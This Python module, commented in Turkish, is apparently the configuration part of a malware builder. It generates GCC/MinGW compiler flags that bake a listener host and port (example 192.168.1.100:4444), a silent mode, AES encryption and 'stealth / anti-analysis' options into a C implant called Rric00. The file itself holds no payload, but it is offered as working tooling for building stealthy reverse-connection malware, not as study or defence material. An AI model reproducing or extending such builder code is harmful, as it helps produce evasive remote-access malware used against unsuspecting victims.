"""
Konfigürasyon ve Derleyici Parametre Yöneticisi (Config Patcher)
config_patcher.py

Bu modül, C kaynak kodlarını fiziksel olarak kopyalamadan veya çoğaltmadan,
GCC/MinGW preprocessor bayrakları (-D) aracılığıyla LHOST, LPORT, SILENT_MODE,
ENABLE_CRYPTO gibi ayarları derleme anında doğrudan enjekte eder (Single Source of Truth).
"""

from typing import List, Dict, Any, Tuple


class ConfigPatcher:
    """
    Rric00 C kodundaki #ifndef ile korunan makroları ezmek (override)
    için derleme bayraklarını (-D) üreten ve yöneten sınıf.
    """

    def __init__(self):
        pass

    def build_compiler_defines(
        self,
        lhost: str,
        lport: int,
        silent: bool = True,
        enable_crypto: bool = False,
        enable_stealth: bool = False
    ) -> List[str]:
        """
        Derleyiciye (gcc / mingw) geçirilecek -D makro tanımlama bayraklarını üretir.

        Örnek Çıktı:
          ['-DDEFAULT_HOST="192.168.1.100"', '-DDEFAULT_PORT=4444', '-DSILENT_MODE', ...]

        :param lhost: Dinleyici IP adresi
        :param lport: Dinleyici Port numarası
        :param silent: Sessiz mod (konsol çıktılarını susturur)
        :param enable_crypto: AES-256 şifrelemeyi etkinleştir
        :param enable_stealth: Gizleme / anti-analiz özelliklerini etkinleştir
        :return: gcc/mingw için bayrak listesi
        """
        defines = [
            f'-DDEFAULT_HOST="{lhost}"',
            f"-DDEFAULT_PORT={int(lport)}",
            f"-DENABLE_CRYPTO={1 if enable_crypto else 0}",
            f"-DENABLE_STEALTH={1 if enable_stealth else 0}",
        ]

        if silent:
            defines.append("-DSILENT_MODE")

        return defines

    def validate_config(self, lhost: str, lport: int) -> Tuple[bool, str]:
        """
        IP ve Port değerlerinin temel geçerliliğini denetler.
        """
        if not (1 <= lport <= 65535):
            return False, f"Geçersiz port numarası: {lport} (1-65535 arasında olmalı)"

        if not lhost or len(lhost.strip()) == 0:
            return False, "LHOST boş bırakılamaz"

        return True, "Konfigürasyon geçerli."
